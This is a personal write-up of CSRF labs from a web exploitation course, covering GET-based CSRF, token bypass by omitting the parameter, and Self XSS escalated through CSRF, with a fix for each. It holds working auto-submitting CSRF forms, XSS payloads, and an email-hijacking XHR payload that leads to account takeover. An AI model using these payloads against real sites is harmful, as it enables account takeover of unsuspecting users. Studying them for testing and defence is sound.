# Cross-Site Request Forgery (CSRF) — Lab Writeups

**Author:** Yagnesh Poojary  
**Course:** Nahamsec Hands-On Web Exploitation  
**Profile:** [TryHackMe](https://tryhackme.com/p/Ryuk77) | [GitHub](https://github.com/VOYAGER-PROBE/web-security-writeups) | [LinkedIn](https://www.linkedin.com/in/yagnesh-poojary-7b7a161a8)

> Personal lab writeups documenting hands-on CSRF testing across multiple scenarios including basic exploitation, token bypass, and Self XSS escalation via CSRF chaining.

---

## Table of Contents

1. [What is CSRF?](#what-is-csrf)
2. [Lab 1 — CSRF via State-Changing GET Request](#lab-1--csrf-via-state-changing-get-request)
3. [Lab 2 — CSRF Token Bypass via Parameter Omission](#lab-2--csrf-token-bypass-via-parameter-omission)
4. [Lab 3 — Self XSS Escalation via CSRF](#lab-3--self-xss-escalation-via-csrf)
5. [CSRF Testing Methodology](#csrf-testing-methodology)
6. [Key Takeaways](#key-takeaways)

---

## What is CSRF?

Cross-Site Request Forgery (CSRF) is an attack that tricks a logged-in victim's browser into sending an unauthorized request to a web application where they are authenticated. The server processes the request as legitimate because the victim's session cookie is automatically attached by the browser.

**Key point:** CSRF does not steal credentials or session cookies. It abuses an existing authenticated session — the browser is the weapon.

**Three conditions required for CSRF:**
1. The victim is authenticated (logged in)
2. The request relies solely on session cookies for authentication
3. The application has no CSRF token or other protection on the endpoint

**Common CSRF targets:**
- Email/password change
- Disable MFA
- Add SSH key or recovery email
- Enable/disable notifications
- Delete account
- Money transfer
- Add administrator

---

## Lab 1 — CSRF via State-Changing GET Request

**Vulnerability Type:** CSRF on a state-changing GET endpoint  
**Severity:** Medium  
**Affected Function:** Disable Notifications

### Concept

Most developers assume CSRF only affects POST requests. This lab demonstrates that GET requests performing state-changing actions are equally vulnerable — and often easier to exploit since any `<img>` tag or link can trigger them without a form.

### Vulnerable Request

```http
GET /notifications?enabled=false HTTP/1.1
Host: target.ctfio.com
Cookie: session=abc123
```

This single GET request disables the user's notifications. It has:
- No CSRF token
- No SameSite cookie protection
- No re-authentication requirement
- State-changing effect

### Why It Is Vulnerable

Browsers automatically attach session cookies to **any** request sent to a domain — regardless of where the request originated. So if an attacker can trick a victim's browser into sending this GET request, the server processes it as if the victim clicked it themselves.

### Building the CSRF PoC

The PoC is built by analyzing the intercepted HTTP request — not by copying HTML from the browser's Elements tab.

| HTTP Request Component | HTML Form Equivalent |
|---|---|
| GET | `method="get"` |
| POST | `method="post"` |
| URL/endpoint | `action="https://target.com/endpoint"` |
| Parameters | `<input type="hidden" name="..." value="...">` |

```html
<form method="get"
      action="https://target.ctfio.com/notifications">
    <input type="hidden" name="enabled" value="false">
    <input type="submit" value="Send">
</form>
```

### How the Attack Works

```
1. Victim is logged into target application
        ↓
2. Victim visits attacker's page containing the CSRF form
        ↓
3. Victim clicks "Send" (or form auto-submits via JavaScript)
        ↓
4. Browser sends:
   GET /notifications?enabled=false
   Cookie: session=abc123  ← automatically attached
        ↓
5. Server processes request — notifications disabled
```

The browser does not care whether the page originated from `file:///` or `https://evil.com` — it attaches the session cookie to any request targeting the victim's domain.

### Auto-Submit Variant (No Click Required)

For a seamless attack, add JavaScript auto-submit:
```html
<form method="get" action="https://target.ctfio.com/notifications" id="csrf">
    <input type="hidden" name="enabled" value="false">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Fix
- Use POST (or PUT/PATCH/DELETE) for all state-changing actions — never GET
- Include a unique, unpredictable CSRF token in every state-changing request
- Validate the token server-side on every request
- Set `SameSite=Strict` or `SameSite=Lax` on session cookies

---

## Lab 2 — CSRF Token Bypass via Parameter Omission

**Vulnerability Type:** CSRF token validation bypass  
**Severity:** High  
**Affected Function:** Password Change

### Concept

Many developers implement CSRF tokens correctly in terms of generation, but fail to enforce their presence on every request. If validation only occurs when the parameter exists, an attacker can bypass protection entirely by removing the parameter.

### Vulnerable Request

```http
POST /password HTTP/1.1

csrf=eyJkYXRhIjp7InVzZXIiOiJhZG1pbiIsInJhbmRvbSI6ImMxMTIxMDA5NmQ1YWI3NDZhYWY3ZmYyZmU5MTdjYjc4In0sInNpZ25hdHVyZSI6IjAzZjhlZTEzZjBkNzgxMTFlMDg1YmIyMjc5OThjMmMxIn0%3D&password=admin1
```

### Server Behavior Analysis

| Request | Server Response |
|---|---|
| Valid CSRF token | ✅ Accepted |
| Empty/invalid CSRF token | ❌ Rejected |
| No `csrf` parameter at all | ✅ **Accepted — bypass found** |

### Root Cause — Vulnerable vs Secure Logic

**Vulnerable backend logic:**
```php
if (isset($_POST['csrf'])) {
    validate_csrf();  // Only validates IF parameter exists
}
update_password();   // Always runs
```

**Secure backend logic:**
```php
if (!validate_csrf()) {
    deny_request();   // Rejects if token missing OR invalid
}
update_password();
```

The difference: validation must be **mandatory**, not conditional.

### Systematic CSRF Token Bypass Testing

When you find a CSRF token, always test these cases in order:

| Test | Payload | Purpose |
|---|---|---|
| Remove token value | `csrf=&password=test` | Test empty validation |
| Remove parameter entirely | `password=test` | **Test optional validation** |
| Change HTTP method | Switch POST → GET | Test method-specific protection |
| Change Content-Type | `application/json` vs `multipart/form-data` | Test parser differences |
| Reuse another account's token | Your token on victim's request | Test session binding |
| Remove Origin/Referer header | Delete from request | Test header validation |

### Other Common CSRF Token Bypasses

**Token not tied to session:**
```
Attacker generates token from own account → uses same token against victim
```

**Double Submit Cookie weakness:**
```http
Cookie: csrf=abc123
POST body: csrf=abc123
```
If attacker can set cookies (via subdomain takeover etc.), validation is meaningless.

**Method override bypass:**
```http
POST /change
_method=PUT    ← framework processes as PUT, validation only on POST
```

**Content-Type bypass:**
Validation exists for `application/x-www-form-urlencoded` but not for `text/plain` or `multipart/form-data`.

### Exploitation PoC

```html
<form action="https://target.com/password" method="POST" id="csrf">
    <input type="hidden" name="password" value="hacked123">
    <!-- No csrf parameter — bypass confirmed -->
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Fix
Enforce CSRF token validation unconditionally:
```python
# Reject if missing
if 'csrf' not in request.form:
    return 403 Forbidden

# Reject if invalid
if not validate_token(request.form['csrf']):
    return 403 Forbidden
```

---

## Lab 3 — Self XSS Escalation via CSRF

**Vulnerability Type:** Self XSS + CSRF chaining → Stored XSS  
**Severity:** High (escalated from Low)  
**Impact:** Session theft, account takeover, admin compromise

### Concept

Self XSS is an XSS vulnerability where the payload executes only in the attacker's own browser — affecting no other user. On its own it is low severity. However, when the vulnerable endpoint lacks CSRF protection, an attacker can force another user to submit the XSS payload into their own account, escalating Self XSS into a genuine Stored XSS attack.

```
Self XSS alone:    "I can attack myself"
Self XSS + CSRF:   "I can make YOU attack yourself"
```

### Understanding Self XSS

Self XSS typically occurs in:
- Profile fields (bio, display name)
- Draft posts or personal notes
- Settings pages
- Admin-only inputs

Example: Entering `<script>alert(1)</script>` in a profile bio field that only you can see = Self XSS. No other user is affected.

### Confirming the XSS

The instructor always tested HTML injection before JavaScript:
```html
<u>test123</u>
```
If the application renders `test123` as underlined text, HTML is not being sanitized — JavaScript will likely execute too.

Vulnerable request:
```http
POST /post HTTP/1.1

name=0000000"><u>test123</u><script>alert()</script>
```

Application rendered:
```html
<p class="text-center">Hello, 0000000">
<u>test123</u>
<script>alert()</script>
```

Confirmed: HTML injection → XSS. But only visible to the logged-in attacker = Self XSS.

### Escalation via CSRF

Since the endpoint has no CSRF protection, the attacker can force the victim to submit the XSS payload into their own account.

**CSRF + Self XSS PoC:**
```html
<form action="https://target.com/profile" method="POST" id="csrf">
    <input type="hidden" name="bio" value='"><script>alert(1)</script>'>
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Full Attack Chain

```
1. Attacker finds Self XSS in profile bio field
        ↓
2. Attacker confirms no CSRF protection on /profile/update
        ↓
3. Attacker hosts malicious HTML page with CSRF form
        ↓
4. Victim visits attacker's page
        ↓
5. Browser auto-submits POST /profile/update with XSS payload
   Cookie: session=victim-session  ← automatically attached
        ↓
6. XSS payload stored in victim's own account/profile
        ↓
7. Victim navigates to their profile page
        ↓
8. XSS payload executes in victim's browser
        ↓
9. Attacker can now steal session tokens, perform ATO, etc.
```

### Why This Is No Longer "Self" XSS

| Type | Who Executes the Payload? |
|---|---|
| Self XSS | Only the attacker |
| Reflected XSS | Victim via crafted link |
| Stored XSS | Any user viewing the stored content |
| Escalated Self XSS | Victim forced to store payload in their own account via CSRF |

The escalation specifically turns a low-severity, no-impact bug into a critical attack chain — demonstrating why combining two individually low-severity issues can produce a high-severity finding.

### Common Escalation Targets

| Vulnerable Input | Why It's Dangerous |
|---|---|
| Profile bio / display name | Visible to other users and admins |
| Post/comment drafts | Can be triggered when admin reviews content |
| Settings / notification preferences | Admin panels often render these |
| Support ticket fields | Support staff see submitted content |

### XSS Payload for Email Hijacking (ATO via CSRF + XSS)

Combining with Lab 7/8 from ATO writeups — once XSS executes in victim context:
```html
<img src=x onerror='var xhr=new XMLHttpRequest();
xhr.open("POST","/api/v1/profile/update",true);
xhr.setRequestHeader("Content-type","application/x-www-form-urlencoded");
xhr.send("email=hacker@hacker.ctf");'>
```
This silently changes the victim's email → attacker triggers password reset → full ATO.

### Fix
- Sanitize all user input before rendering (output encoding)
- Enforce CSRF tokens on every state-changing endpoint
- Implement Content Security Policy (CSP)
- Set `HttpOnly` + `Secure` on session cookies to limit XSS impact

---

## CSRF Testing Methodology

### Step-by-Step Workflow

**Step 1 — Identify state-changing actions:**
Any feature that modifies server-side data is a CSRF candidate:
```
Change email / password / phone
Disable MFA / 2FA
Add SSH key or recovery email
Enable/disable notifications
Delete account
Transfer money or change billing
Add or remove administrators
```

**Step 2 — Intercept the legitimate request** in Burp Suite and record:
- HTTP method (GET/POST/PUT/PATCH)
- Endpoint URL
- All parameters and their values
- Whether a CSRF token is present

**Step 3 — Check protections:**
- Is there a CSRF token in the body or headers?
- Is `SameSite` set on session cookies?
- Is Origin or Referer being validated?

**Step 4 — Test bypass conditions:**
- Remove token value (empty string)
- Remove parameter entirely
- Switch HTTP method
- Change Content-Type
- Reuse token from another account

**Step 5 — Build the PoC** from the intercepted request — not from the browser's Elements panel. The HTTP request is the source of truth.

**Step 6 — Test whether a logged-in browser accepts the forged request.**

---

## Key Takeaways

**CSRF abuses sessions, not credentials.** The attacker never needs to know the victim's username, password, or session cookie. The browser supplies everything automatically.

**Every CSRF PoC is handcrafted** from the intercepted HTTP request. There is no universal payload — the form method, action, and hidden inputs are derived directly from what Burp Suite shows you.

**Test all HTTP methods.** GET requests performing state changes are valid CSRF targets and often easier to exploit than POST.

**CSRF tokens are only effective when mandatory.** Always test whether removing the parameter entirely bypasses validation — this is one of the most common real-world bypasses.

**Self XSS is not always low severity.** When combined with a CSRF-vulnerable endpoint, Self XSS can be escalated into full Stored XSS affecting other users — including admins. Always check whether the vulnerable input endpoint is CSRF-protected before dismissing a Self XSS finding.

---

*Writeups based on hands-on lab completion from Nahamsec's Hands-On Web Exploitation course*
